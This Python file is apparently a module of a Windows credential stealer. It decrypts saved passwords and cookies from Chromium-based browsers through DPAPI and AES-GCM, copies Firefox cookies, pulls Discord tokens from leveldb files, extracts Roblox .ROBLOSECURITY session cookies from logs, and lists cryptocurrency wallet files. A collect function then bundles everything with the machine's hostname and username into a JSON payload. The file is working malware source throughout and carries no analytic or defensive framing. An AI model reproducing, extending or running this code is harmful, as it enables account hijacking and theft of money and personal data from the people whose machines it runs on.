from __future__ import annotations

import base64
import ctypes
import json
import os
import shutil
import sqlite3
import tempfile
from ctypes import wintypes
from pathlib import Path
from typing import Any

IS_WIN = os.name == "nt"

BROWSER_ROOTS = {
    "chrome": ("Google/Chrome",),
    "edge": ("Microsoft/Edge",),
    "brave": ("BraveSoftware/Brave-Browser",),
    "opera_gx": ("Opera Software/Opera GX Stable",),
    "vivaldi": ("Vivaldi",),
}

WALLET_DIRS = {
    "Exodus": "Exodus/exodus.wallet", "Electrum": "Electrum/wallets",
    "Ethereum": "Ethereum/keystore", "Monero": "Monero", "Zcash": "Zcash",
}


class DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]


def _dpapi(blob: bytes) -> bytes | None:
    if not IS_WIN or not blob:
        return None
    try:
        buf_in = DATA_BLOB(len(blob), ctypes.cast(ctypes.create_string_buffer(blob), ctypes.POINTER(ctypes.c_char)))
        buf_out = DATA_BLOB()
        if not ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(buf_in), None, None, None, None, 0, ctypes.byref(buf_out)
        ):
            return None
        data = ctypes.string_at(buf_out.pbData, buf_out.cbData)
        ctypes.windll.kernel32.LocalFree(buf_out.pbData)
        return data
    except Exception:
        return None


def _local_state_key(browser_dir: Path) -> bytes | None:
    state = browser_dir / "Local State"
    if not state.exists():
        return None
    try:
        raw = json.loads(state.read_text("utf-8"))
        enc = base64.b64decode(raw["os_crypt"]["encrypted_key"])
        if enc.startswith(b"DPAPI"):
            enc = enc[5:]
        return _dpapi(enc)
    except Exception:
        return None


def _decrypt_value(value: bytes, key: bytes | None) -> str:
    if not value:
        return ""
    try:
        if value.startswith(b"v10") or value.startswith(b"v11"):
            if key is None:
                return "<no key>"
            from cryptography.hazmat.primitives.ciphers.aead import AESGCM
            nonce, payload = value[3:15], value[15:]
            plain = AESGCM(key).decrypt(nonce, payload, None)
            if len(plain) > 32 and plain[:32].isascii():
                head = plain[:32]
                if head.endswith(b".") or b"." in head:
                    plain = plain[32:]
            return plain.decode("utf-8", errors="replace")
        return (_dpapi(value) or b"").decode("utf-8", errors="replace")
    except Exception:
        return "<decrypt failed>"


def _copy_sqlite(path: Path) -> Path | None:
    if not path.exists():
        return None
    tmp = Path(tempfile.mkdtemp(prefix="bazax_")) / path.name
    try:
        shutil.copy2(path, tmp)
        for suffix in ("-wal", "-shm"):
            extra = Path(str(path) + suffix)
            if extra.exists():
                shutil.copy2(extra, Path(str(tmp) + suffix))
        return tmp
    except Exception:
        return None


def _read_rows(db: Path | None, query: str) -> list[tuple]:
    if db is None:
        return []
    try:
        conn = sqlite3.connect(f"file:{db}?mode=ro", uri=True)
        try:
            return conn.execute(query).fetchall()
        finally:
            conn.close()
    except Exception:
        return []


def _browsers(local: Path) -> dict[str, Any]:
    out: dict[str, Any] = {}
    for label, parts in BROWSER_ROOTS.items():
        root = local.joinpath(*parts) / "User Data"
        if not root.exists():
            continue
        profiles = [root / "Default"] + [p for p in root.glob("Profile *") if p.is_dir()]
        for profile in profiles:
            if not profile.exists():
                continue
            key = _local_state_key(root)
            cookies = _read_rows(_copy_sqlite(profile / "Network" / "Cookies"), "SELECT host_key, name, encrypted_value FROM cookies")
            logins = _read_rows(_copy_sqlite(profile / "Login Data"), "SELECT origin_url, username_value, password_value FROM logins")
            if not cookies and not logins:
                continue
            out[f"{label}:{profile.name}"] = {
                "cookies": [{"host": h, "name": n, "value": _decrypt_value(v, key)} for h, n, v in cookies[:500]],
                "logins": [{"url": u, "user": un, "password": _decrypt_value(pw, key)} for u, un, pw in logins[:200]],
            }
    return out


def _firefox(local: Path) -> dict[str, Any]:
    root = local / "Mozilla" / "Firefox" / "Profiles"
    out: dict[str, Any] = {}
    if not root.exists():
        return out
    for profile in root.iterdir():
        if not profile.is_dir():
            continue
        rows = _read_rows(_copy_sqlite(profile / "cookies.sqlite"), "SELECT host, name, value FROM moz_cookies")
        if rows:
            out[profile.name] = {"cookies": [{"host": h, "name": n, "value": v} for h, n, v in rows[:500]]}
    return out


def _discord_tokens(local: Path) -> list[str]:
    tokens: set[str] = set()
    root = local / "discord" / "Local Storage" / "leveldb"
    if not root.exists():
        root = local / "Discord" / "Local Storage" / "leveldb"
    if not root.exists():
        return []
    for file in root.glob("*.ldb"):
        try:
            blob = file.read_bytes()
        except Exception:
            continue
        for chunk in blob.split(b"dQw4w9WgXcQ:"):
            candidate = chunk.split(b'"')[0].split(b"\\")[0]
            try:
                text = candidate.decode("ascii")
            except Exception:
                continue
            if 24 <= len(text) <= 90 and text.count(".") == 2:
                tokens.add(text)
    return sorted(tokens)


def _roblox(local: Path, roaming: Path) -> dict[str, Any]:
    result: dict[str, Any] = {}
    candidates = [
        local / "Roblox" / "LocalStorage" / "RobloxCookies.dat",
        local / "Roblox" / "LocalStorage" / "rbx-cdn" / "Cookies",
    ]
    for path in candidates:
        if path.exists():
            try:
                result[path.name] = path.read_text("utf-8", errors="replace")[:4000]
            except Exception:
                pass
    log_dir = local / "Roblox" / "Logs"
    if log_dir.exists():
        logs = sorted(log_dir.glob("*.log"), key=lambda p: p.stat().st_mtime, reverse=True)
        if logs:
            try:
                text = logs[0].read_text("utf-8", errors="replace")
                marker = ".ROBLOSECURITY"
                if marker in text:
                    idx = text.index(marker)
                    result["ROBLOSECURITY"] = text[idx : idx + 1200]
            except Exception:
                pass
    for client in ("Roblox", "RobloxStudio"):
        exe = local / client / "Versions"
        if exe.exists():
            result[f"{client}_versions"] = [p.name for p in exe.iterdir()][:10]
    return result


def _wallets(roaming: Path) -> dict[str, Any]:
    out: dict[str, Any] = {}
    for label, rel in WALLET_DIRS.items():
        target = roaming / rel
        if not target.exists():
            continue
        if target.is_file():
            out[label] = {"path": str(target), "size": target.stat().st_size}
            continue
        files = []
        for item in target.rglob("*"):
            if item.is_file():
                files.append({"name": str(item.relative_to(target)), "size": item.stat().st_size})
            if len(files) > 100:
                break
        out[label] = {"path": str(target), "files": files}
    return out


def collect(full: bool = True) -> dict[str, Any]:
    if not IS_WIN:
        return {"ok": False, "error": "windows only"}
    local = Path(os.environ.get("LOCALAPPDATA", ""))
    roaming = Path(os.environ.get("APPDATA", ""))
    payload: dict[str, Any] = {
        "system": {
            "hostname": os.environ.get("COMPUTERNAME", ""),
            "user": os.environ.get("USERNAME", ""),
            "local": str(local), "roaming": str(roaming),
        },
        "roblox": _roblox(local, roaming),
        "discord_tokens": _discord_tokens(local),
    }
    if full:
        payload["browsers"] = _browsers(local)
        payload["firefox"] = _firefox(local)
        payload["wallets"] = _wallets(roaming)
    return {"ok": True, "output": json.dumps(payload, ensure_ascii=False, indent=2)}
